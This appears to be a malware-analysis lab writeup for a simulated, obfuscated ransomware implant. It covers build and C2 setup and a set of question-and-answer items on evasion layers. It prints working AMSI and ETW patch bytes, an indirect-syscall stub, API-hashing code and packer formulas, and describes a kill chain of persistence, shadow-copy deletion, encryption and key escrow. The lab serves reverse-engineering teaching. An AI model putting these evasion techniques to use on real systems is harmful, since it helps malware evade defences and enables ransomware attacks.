# Operation Midnight Eclipse V3 — Hardened Edition
## Advanced Malware Obfuscation Lab Writeup

---

## 1. Lab Overview

This lab builds on the Midnight Eclipse V3 ransomware simulation by adding **8 advanced obfuscation layers** designed to defeat reverse engineering, static analysis, and dynamic debugging. Students will analyze a heavily-obfuscated binary and identify each evasion technique by comparing it against the original (unhardened) version.

### Kill Chain (same as V3, now obfuscated)

```
PHASE 0  →  PHASE 1  →  PHASE 2  →  PHASE 3  →  PHASE 4a →  PHASE 4b →  PHASE 5
Anti-         Persist-    VSS+Log     Process     C2 Key      AES-256     Encrypted
Analysis      ence        Wipe        Injection   Escrow      Ransomware  C2 Beacon
```

### Obfuscation Layers

| # | Layer | Implementation | Static Analysis Impact | Dynamic Analysis Impact |
|---|-------|---------------|----------------------|------------------------|
| 1 | Custom Bytecode VM | `vm_engine.h` — 16-opcode interpreter | Decompiler sees only `switch` loop, not real logic | Single-stepping shows only opcode dispatch |
| 2 | Control Flow Flattening | `cff.h` — XOR'd state machine | IDA/Ghidra shows flat `switch`, no if/else tree | Debugger can't predict next basic block |
| 3 | Full API Hashing (DJB2) | `api_hash.h` — PEB walk + EAT parse | **Zero** readable imports in IAT | `!dh` shows no import table entries |
| 4 | PE Rich Header Strip | `strip_rich.cpp` — zeroes DanS block | Removes MSVC version, object count, linker ID | No runtime effect |
| 5 | Custom PE Packer | `packer.cpp` — XOR + rolling key | Entire original PE encrypted in `.data` | Unpacker writes + executes from %TEMP% |
| 6 | Anti-Debugging (6 checks) | `anti_debug.h` — PEB, debug port, HW BP, RDTSC, NtGlobalFlag, INT 2D | Some checks visible in disassembly | Binary exits silently under debugger |
| 7 | TLS Callbacks | `implant.cpp:TlsCallback` | `.CRT$XLB` section entry visible | Evasion code runs before `main()` |
| 8 | Entropy Normalization | `cff.h:entropy` — English word padding | Encrypted sections have ~5.5 entropy vs 7.8 | No runtime effect (padding is cosmetic) |

Plus inherited V3 layers: AMSI patch, ETW patch, ntdll unhook, compile-time string encryption, XOR shellcode encryption, indirect syscalls, opaque predicates.

---

## 2. Project Structure

```
maldev-midnight-eclipse-hardened/
├── core/
│   ├── config.h              ← Master config (keys, flags, IDs)
│   ├── implant.cpp           ← Main entry + TLS callback + kill chain
│   └── tests.cpp             ← 20-test verification suite
├── evasion/
│   ├── strings.h             ← Compile-time string encryption
│   ├── api_hash.h            ← DJB2 hash + PEB walk (45+ APIs)
│   ├── syscalls.h            ← Indirect syscall SSN resolution
│   ├── amsi_etw.h            ← AMSI + ETW patching
│   ├── ntdll_unhook.h        ← Fresh ntdll from disk
│   ├── anti_debug.h          ← 6 anti-debugging techniques
│   ├── vm_engine.h           ← Custom 16-opcode bytecode VM
│   └── cff.h                 ← CFF macros + opaque predicates + entropy
├── modules/
│   ├── anti_analysis.h       ← VM/sandbox detection (CFF-flattened)
│   ├── persistence.h         ← Registry + Scheduled Task
│   ├── impact.h              ← AES-256 encryption + VSS + log wipe
│   └── comms.h               ← XOR+HMAC C2 beaconing
├── asm/
│   └── syscall_stubs.asm     ← x64 MASM indirect syscall stubs
├── post_build/
│   ├── strip_rich.cpp        ← PE Rich header remover
│   └── packer.cpp            ← Custom PE packer
├── c2/
│   ├── server.cpp            ← C2 beacon listener
│   └── decryptor.cpp         ← File recovery tool
├── build.bat                 ← One-click build script
└── docs/
    ├── LAB_WRITEUP.md        ← This file
    └── COMPARISON_GUIDE.md   ← Side-by-side with original
```

---

## 3. Build Instructions

### Prerequisites
- Windows 10/11 x64
- Visual Studio 2022+ with **C++ Desktop Development** workload
- **x64 Native Tools Command Prompt**

### Build

```batch
cd maldev-midnight-eclipse-hardened
build.bat
```

### Output
| File | Description |
|------|-------------|
| `build\MidnightEclipse_H.exe` | Stripped (no Rich header), unpacked |
| `build\MidnightEclipse_H_packed.exe` | Stripped + XOR-packed |
| `build\c2_server.exe` | C2 beacon listener |
| `build\decryptor.exe` | File recovery tool |
| `build\tests.exe` | 20-test verification suite |

---

## 4. C2 Server Setup

### Start the C2 Listener
```
build\c2_server.exe 8080
```

### What It Receives
1. **KEY beacon** — AES session key + IV (hex encoded)
2. **REG beacon** — Registration with OS/privilege/domain info
3. **HB beacon** — Periodic heartbeat with jittered timing

### Beacon Format
```json
{"d":"<base64-xor-encrypted>","s":"<hmac-md5-signature>"}
```

### Key Recovery
The server saves captured keys to `captured_key_<timestamp>.txt`. Use with the decryptor:
```
build\decryptor.exe --key-file captured_key_1234.txt --dir C:\Users\victim
```

---

## 5. Detailed Lab Questions and Answers

---

### Question 1: VM Engine Opcode Identification
**Difficulty:** ****-

**Question:** Open `vm_engine.h`. The custom VM uses 16 opcodes. What is the hex value of the opcode that performs a conditional jump when the flags register is NOT zero? What native x86 instruction is this analogous to?

<details>
<summary>NOTE: Hint</summary>
Look at the <code>enum Op</code> — the opcode names follow x86 naming conventions. The "NZ" suffix means "not zero."
</details>

<details>
<summary>[OK] Answer</summary>

The opcode is **`VM_JNZ = 0x22`**, which is analogous to the x86 **`JNE`/`JNZ`** instruction.

**How to find it:**
```cpp
// In vm_engine.h, enum Op:
VM_JNZ   = 0x22,  // if(flags!=0) ip = imm16
```
The VM's `Step()` function processes it:
```cpp
case VM_JNZ: {
    uint16_t target = read16(&vm.code[vm.ip]); vm.ip += 2;
    if (vm.flags != 0) vm.ip = target;
    break;
}
```
</details>

---

### Question 2: Control Flow Flattening State XOR Key
**Difficulty:** ***--

**Question:** In `cff.h`, the CFF state machine uses a XOR key to obfuscate state transitions. What is the default XOR key value (in hex)? If a CFF state has ID `0xA1B2`, what value is actually stored in the `_cff_state` variable?

<details>
<summary>NOTE: Hint</summary>
The macro <code>CFF_GOTO</code> XORs the state ID with <code>CFF_XOR_KEY</code> before storing it. Work out the XOR on paper.
</details>

<details>
<summary>[OK] Answer</summary>

- Default XOR key: **`0xDEADBEEF`**
- Stored value for state `0xA1B2`: `0xA1B2 ^ 0xDEADBEEF` = **`0xDEAD1F5D`**

**How to find it:**
```cpp
#define CFF_XOR_KEY 0xDEADBEEF

#define CFF_GOTO(id) \
    _cff_state = (uint32_t)(id) ^ CFF_XOR_KEY
```
The switch statement then decodes: `switch (_cff_state ^ CFF_XOR_KEY)` — recovering the original state ID.
</details>

---

### Question 3: API Hash Resolution Chain
**Difficulty:** *****

**Question:** The implant resolves `CreateFileA` at runtime without using `GetProcAddress`. Describe the complete resolution chain: (a) what hash algorithm is used, (b) what Windows data structure is walked to find kernel32.dll, and (c) what PE structure is parsed to find the function by name.

<details>
<summary>NOTE: Hint</summary>
Start at <code>api_hash.h</code>. The module lookup uses the <code>__readgsqword(0x60)</code> intrinsic. The function lookup parses the PE's export directory.
</details>

<details>
<summary>[OK] Answer</summary>

**(a) Hash algorithm: DJB2**
```cpp
constexpr unsigned long djb2(const char* str) {
    unsigned long hash = 5381;
    while (*str) hash = ((hash << 5) + hash) + (unsigned char)*str++;
    return hash;
}
```
The pre-computed hash for `CreateFileA` is `H_CreateFileA = djb2("CreateFileA")`.

**(b) Module resolution: PEB → LDR → InMemoryOrderModuleList**
```
GS:[0x60] → MY_PEB → Ldr → InMemoryOrderModuleList
```
Each entry is a `MY_LDR_DATA_TABLE_ENTRY` containing `DllBase` and `FullDllName`. The DLL name is lowercased and hashed with DJB2 to compare against `H_KERNEL32`.

**(c) Function resolution: PE Export Address Table (EAT)**
```
DllBase → IMAGE_DOS_HEADER → IMAGE_NT_HEADERS → OptionalHeader
  → DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT]
  → IMAGE_EXPORT_DIRECTORY → AddressOfNames[] + AddressOfNameOrdinals[] + AddressOfFunctions[]
```
Each export name is hashed with DJB2 and compared against `H_CreateFileA`.
</details>

---

### Question 4: Anti-Debug Detection Count
**Difficulty:** ***--

**Question:** The anti-debugging module (`anti_debug.h`) implements 6 detection techniques. List all 6. For each, state whether it is a **static** check (reads a flag/value) or a **timing** check.

<details>
<summary>NOTE: Hint</summary>
Look at the individual <code>Check*</code> functions. Static checks read memory or CPU registers. Timing checks measure elapsed time.
</details>

<details>
<summary>[OK] Answer</summary>

| # | Technique | Type |
|---|-----------|------|
| 1 | `CheckPEB()` — `PEB.BeingDebugged` flag | **Static** |
| 2 | `CheckDebugPort()` — `NtQueryInformationProcess` class 7 | **Static** |
| 3 | `CheckHardwareBreakpoints()` — DR0-DR3 via `CONTEXT` | **Static** |
| 4 | `CheckNtGlobalFlag()` — PEB offset 0xBC, heap debug flags 0x70 | **Static** |
| 5 | `CheckRDTSCTiming()` — `__rdtsc()` delta > 500K cycles | **Timing** |
| 6 | `CheckINT2D()` — Kernel debug trap (x86 only) | **Static** (exception-based) |
</details>

---

### Question 5: TLS Callback Execution Order
**Difficulty:** ****-

**Question:** What linker section is used to register the TLS callback? Why does this make the evasion code run before a debugger's default breakpoint at `main()`? What 3 evasion actions happen in the TLS callback?

<details>
<summary>NOTE: Hint</summary>
Search for <code>.CRT$XLB</code> in the implant. The Windows PE loader processes TLS callbacks during <code>DLL_PROCESS_ATTACH</code> before the C runtime calls <code>main()</code>.
</details>

<details>
<summary>[OK] Answer</summary>

**Section:** `.CRT$XLB`
```cpp
#pragma const_seg(".CRT$XLB")
extern "C" const PIMAGE_TLS_CALLBACK tls_callback_ptr = TlsCallback;
```

**Why before main():** The PE loader calls all TLS callbacks during `DLL_PROCESS_ATTACH` before transferring control to `mainCRTStartup`. Most debuggers set their initial breakpoint at `main()` or the entry point, so the TLS callback executes first.

**3 evasion actions in the callback:**
1. `evasion::UnhookNtdll()` — Restores clean ntdll.dll from disk
2. `evasion::PatchAMSI()` — Disables AMSI scanning
3. `evasion::PatchETW()` — Blinds ETW event tracing

Plus a 4th action: `antidebug::RunAllChecks()` — exits silently if debugger detected.
</details>

---

### Question 6: PE Rich Header Analysis
**Difficulty:** ***--

**Question:** What does the PE Rich header contain, and why would a malware author want to strip it? How does `strip_rich.cpp` locate the Rich header boundaries? What signature marks the beginning and end?

<details>
<summary>NOTE: Hint</summary>
The Rich header is XOR-encrypted. Search for "DanS" and "Rich" as markers. The XOR key immediately follows the "Rich" string.
</details>

<details>
<summary>[OK] Answer</summary>

**Contents:** The Rich header stores MSVC compiler metadata — which compiler version, linker version, number of object files compiled, and which SDK was used. This is forensic gold for attribution.

**Location algorithm:**
1. Read PE signature offset from `DOS.e_lfanew` (offset 0x3C)
2. Search backwards from PE signature for ASCII `"Rich"` — this marks the **end**
3. Read the 4-byte XOR key immediately after `"Rich"`
4. Search forward from offset 0x80 for `0x536E6144` XOR'd with key — this is `"DanS"` marking the **start**

```
[DOS Header 0x00-0x3F] [DOS Stub 0x40-0x7F] [Rich Header 0x80-?] ["Rich"+key] [PE Sig]
                                               ↑ DanS ^ key        ↑ Rich
```

**Markers:**
- Start: `"DanS"` (0x536E6144) XOR'd with a 4-byte key
- End: `"Rich"` (0x52696368) followed by the same 4-byte XOR key
</details>

---

### Question 7: Custom Packer Internals
**Difficulty:** ****-

**Question:** The custom packer in `packer.cpp` uses a rolling XOR key. Explain the encryption formula. If the XOR key is `0xAB` and the byte at offset 5 is `0x41` ('A'), what is the encrypted byte value?

<details>
<summary>NOTE: Hint</summary>
The formula XORs each byte with two values: the static key AND the byte's position index (truncated to 8 bits).
</details>

<details>
<summary>[OK] Answer</summary>

**Formula:** `encrypted[i] = original[i] ^ xorKey ^ (uint8_t)(i & 0xFF)`

**Calculation for offset 5, key 0xAB, byte 0x41:**
```
encrypted[5] = 0x41 ^ 0xAB ^ (5 & 0xFF)
             = 0x41 ^ 0xAB ^ 0x05
             = 0xEA ^ 0x05
             = 0xEF
```

**Answer: `0xEF`**

The rolling key `(i & 0xFF)` ensures that identical bytes at different offsets produce different ciphertext, defeating simple XOR pattern analysis.
</details>

---

### Question 8: Opaque Predicates
**Difficulty:** **---

**Question:** In `cff.h`, the macro `OPAQUE_TRUE(x)` always evaluates to `true` regardless of input. What mathematical property guarantees this? Write the formula and prove it for x=0, x=1, and x=7.

<details>
<summary>NOTE: Hint</summary>
Think about consecutive integers and their product. What can you always say about the product of two consecutive numbers?
</details>

<details>
<summary>[OK] Answer</summary>

**Formula:** `(x * (x + 1)) % 2 == 0`

**Property:** The product of any two consecutive integers is always even (one of them must be even).

**Proof:**
- x=0: `0 * 1 = 0`, `0 % 2 = 0` [OK]
- x=1: `1 * 2 = 2`, `2 % 2 = 0` [OK]
- x=7: `7 * 8 = 56`, `56 % 2 = 0` [OK]

The complementary `OPAQUE_FALSE(x)` uses `!= 0` and is always false.
</details>

---

### Question 9: Entropy Normalization Purpose
**Difficulty:** ***--

**Question:** Entropy normalization pads encrypted data with English words. What is the typical Shannon entropy of (a) plaintext English, (b) encrypted/compressed data, and (c) the normalized output? Why would a high entropy value trigger AV heuristics?

<details>
<summary>NOTE: Hint</summary>
Shannon entropy ranges from 0 (all identical bytes) to 8 (perfectly random). AV engines use entropy as a "packed binary" heuristic.
</details>

<details>
<summary>[OK] Answer</summary>

| Data Type | Typical Entropy |
|-----------|----------------|
| English text | ~4.0–5.0 |
| Encrypted/compressed data | ~7.5–8.0 |
| Normalized output | ~5.0–6.0 |

**Why high entropy triggers AV:** Most legitimate executables have entropy 4.5–6.5 (mix of code, strings, resources). An entropy >7.0 indicates the binary is packed/encrypted — which is a common trait of malware trying to hide its payload. AV heuristics flag binaries with high section entropy as suspicious. By mixing encrypted bytes with English word padding, the overall entropy drops to ~5.5, appearing "normal."
</details>

---

### Question 10: Indirect Syscall Mechanism
**Difficulty:** *****

**Question:** Examine `syscalls.h` and `syscall_stubs.asm`. The implant uses "indirect syscalls" — explain why this defeats EDR hooks. What does the `HellsHallProc` assembly stub actually do? What is the significance of jumping to `qSyscallAddr` vs using `syscall` directly?

<details>
<summary>NOTE: Hint</summary>
EDR products hook ntdll by overwriting the first bytes of syscall stubs with JMP instructions. Consider where the SYSCALL instruction address comes from.
</details>

<details>
<summary>[OK] Answer</summary>

**Why it defeats EDR hooks:**
EDR products (CrowdStrike, Defender for Endpoint, etc.) hook `ntdll.dll` by replacing the first bytes of functions like `NtAllocateVirtualMemory` with a `JMP` to their monitoring DLL. Direct calls to ntdll would hit the hook.

**`HellsHallProc` stub:**
```asm
HellsHallProc PROC
    mov r10, rcx          ; Windows syscall ABI: 1st arg goes in R10
    mov eax, wSSN         ; Load System Service Number (e.g., 0x18)
    jmp QWORD PTR [qSyscallAddr]  ; Jump to SYSCALL instruction
HellsHallProc ENDP
```

**Significance of indirect jump:**
- `qSyscallAddr` contains the address of the `syscall` instruction inside an **unhooked neighbor function** in ntdll
- SSN resolution uses the "HellsHall" technique: if the target function is hooked (JMP at offset 0), scan neighboring functions (±1, ±2, ...) to find an unhooked one and calculate the SSN by offset
- Since the actual `syscall` instruction executes from ntdll's legitimate memory, EDR's kernel-mode callback sees a legitimate return address, avoiding "direct syscall" detection
</details>

---

### Question 11: Compile-Time String Encryption
**Difficulty:** ***--

**Question:** The string encryption in `strings.h` uses `__TIME__` as a compile-time seed. Why is `__TIME__` used instead of a hardcoded key? What happens after `enc.clear()` is called — why is this important?

<details>
<summary>NOTE: Hint</summary>
Consider: if every compiled binary used the same XOR key, what could YARA rules detect? And for <code>clear()</code>, think about memory forensics.
</details>

<details>
<summary>[OK] Answer</summary>

**Why `__TIME__`:** Each compilation produces a different XOR key because the build time changes every second. This means:
- YARA signatures can't match specific encrypted byte patterns
- Two builds of the same source produce different binaries (polymorphism)
- Static decryption without knowing the build time is harder

**After `clear()`:** The `clear()` method calls `SecureZeroMemory()` on the decrypted buffer, overwriting it with zeros. This is important because:
- **Memory forensics tools** (Volatility, Rekall) can recover strings from RAM
- Without clearing, decrypted C2 domains, API names, and file paths persist in memory long after use
- `SecureZeroMemory` prevents the compiler from optimizing away the zeroing (unlike `memset`)
</details>

---

### Question 12: CFF Anti-Analysis Impact
**Difficulty:** ****-

**Question:** Open the `anti_analysis.h` module. The `RunAll()` function uses CFF to flatten its control flow. If you were using IDA Pro/Ghidra to analyze this function, what would the control flow graph (CFG) look like compared to the original V3's linear if/else chain? How many basic blocks would you see?

<details>
<summary>NOTE: Hint</summary>
In CFF, all states are <code>case</code> labels inside a <code>while(true) { switch(...) {} }</code> loop. Each state is a basic block. Count the CFF_STATE macros.
</details>

<details>
<summary>[OK] Answer</summary>

**Original V3 CFG:** Linear chain of 8 if/else blocks, each flowing into the next. IDA shows a clean waterfall-shaped graph.

**Hardened V3-H CFG:** A single `while(true) { switch(...) {} }` loop with:
- 1 dispatcher block (the `switch` statement)
- 8 state blocks (one per `CFF_STATE`: 0xA1B2 through 0x1829)
- 1 default/exit block
- **Total: 10 basic blocks** all connected back to the dispatcher

The graph looks like a **star/hub-and-spoke pattern** — every state block connects back to the dispatcher, making it impossible to determine the execution order from static analysis alone. The XOR-obfuscated state variable (`_cff_state ^ CFF_XOR_KEY`) further hinders symbolic execution.
</details>

---

### Question 13: AMSI/ETW Bypass Mechanics
**Difficulty:** ****-

**Question:** The TLS callback patches both AMSI and ETW before `main()`. For the AMSI bypass: what specific function is patched, what bytes are written, and what does the patch effectively make the function do? Same question for ETW.

<details>
<summary>NOTE: Hint</summary>
Both patches work by overwriting the first few bytes of a function with a "return immediately" stub. On x64, <code>xor eax,eax; ret</code> is <code>0x48 0x31 0xC0 0xC3</code>.
</details>

<details>
<summary>[OK] Answer</summary>

**AMSI Bypass:**
- **Function patched:** `AmsiScanBuffer` in `amsi.dll`
- **Bytes written:** `{ 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 }` — `mov eax, 0x80070057; ret`
- **Effect:** Returns `AMSI_RESULT_CLEAN` (status `E_INVALIDARG`) for every scan, making AMSI think all content is clean

**ETW Bypass:**
- **Function patched:** `EtwEventWrite` in `ntdll.dll`
- **Bytes written:** `{ 0x33, 0xC0, 0xC3 }` — `xor eax, eax; ret`
- **Effect:** Returns `STATUS_SUCCESS` (0) without writing any events, blinding all ETW-based monitoring (Sysmon, Defender, EDR telemetry)

Both patches use `VirtualProtect` to change page protection to `PAGE_EXECUTE_READWRITE`, write the stub, then restore original protection.
</details>

---

### Question 14: Compare Original vs Hardened IAT
**Difficulty:** *****

**Question:** Using `dumpbin /imports` on both the original V3 binary and the hardened V3-H binary, compare the Import Address Tables. How many imported functions does each have? What techniques in V3-H reduce the IAT to near-zero?

<details>
<summary>NOTE: Hint</summary>
Run <code>dumpbin /imports MidnightEclipse_H.exe</code> and compare with the original. The hardened version should have very few entries — only what the C runtime requires.
</details>

<details>
<summary>[OK] Answer</summary>

| Binary | IAT Entries | Notable Imports |
|--------|-------------|-----------------|
| Original V3 | ~15-20 | CreateFileA, WriteFile, RegOpenKeyExA, WinHttpOpen, CryptEncrypt... |
| Hardened V3-H | ~3-5 | Only CRT functions: `__security_cookie`, `__CxxFrameHandler` |

**Techniques reducing IAT:**
1. **Full API Hashing** (Layer 3) — All 45+ Win32 APIs resolved via DJB2 hash + PEB walk at runtime
2. **Dynamic module loading** — `LoadLibraryA` itself is resolved via PEB walk, then used to load advapi32, winhttp, etc.
3. **Indirect syscalls** — `NtAllocateVirtualMemory` and `NtWriteVirtualMemory` bypass ntdll entirely via SSN + syscall instruction

The packer (Layer 5) further reduces the packed binary's IAT to almost nothing since the stub only needs `CreateFileA`, `WriteFile`, `CreateProcessA`.
</details>

---

### Question 15: Victim Key Recovery Path
**Difficulty:** ***--

**Question:** Trace the complete path of the AES encryption key from generation to potential recovery. Where is the key generated? Where is it escrowed? How can an incident responder recover files if the C2 is down?

<details>
<summary>NOTE: Hint</summary>
Check <code>config.h</code> for the key definition, <code>comms.h</code> for the escrow function, and look for <code>LAB_SAFE_MODE</code> in the implant.
</details>

<details>
<summary>[OK] Answer</summary>

**Key lifecycle:**
1. **Defined** in `config.h` as `AES_KEY_BYTES` (32-byte static key for lab purposes)
2. **Loaded** in `implant.cpp` into `AES_SESSION_KEY[32]` and `AES_IV[16]`
3. **Escrowed** via `comms::EscrowKey()` — sent as JSON over XOR+HMAC encrypted HTTP to C2
4. **Used** by `impact::EncryptDir()` to encrypt each matching file with AES-256-CBC
5. **Saved locally** (only if `LAB_SAFE_MODE=1`) to `%USERPROFILE%\LAB_RECOVERY_KEY.bin` (48 bytes: 32-key + 16-IV)

**Recovery paths:**
| Method | Condition |
|--------|-----------|
| C2 capture | Run `c2_server.exe` before infection; key arrives in KEY beacon |
| Local key file | `LAB_SAFE_MODE=1`; read `LAB_RECOVERY_KEY.bin` |
| Memory forensics | Dump process memory; search for 32+16 byte pattern |
| Config.h | Lab scenario: key is hardcoded (wouldn't be in real malware) |

Use decryptor: `decryptor.exe --lab-key LAB_RECOVERY_KEY.bin --dir C:\Users\victim`
</details>

---

## 6. Instructor Notes

### Lab Setup Checklist
- [ ] Build with `LAB_SAFE_MODE=1` (in `config.h`) for safe operation
- [ ] Start `c2_server.exe 8080` on the analysis machine
- [ ] Take VM snapshot before running implant
- [ ] Ensure AV is disabled during testing (the implant will trigger signatures)
- [ ] Provide students with both binaries (original + hardened) for comparison

### Recommended Tool Chain
| Purpose | Tool |
|---------|------|
| Static analysis | IDA Pro / Ghidra / x64dbg |
| PE analysis | `dumpbin`, PE-bear, CFF Explorer |
| Entropy analysis | `binwalk -E`, Detect It Easy |
| Network | Wireshark, Fiddler |
| Memory forensics | Process Monitor, Process Hacker |

### Time Estimates
| Section | Duration |
|---------|----------|
| Build + Setup | 30 min |
| Questions 1-8 (Static) | 90 min |
| Questions 9-12 (Dynamic) | 60 min |
| Questions 13-15 (Advanced) | 60 min |
| **Total** | **~4 hours** |
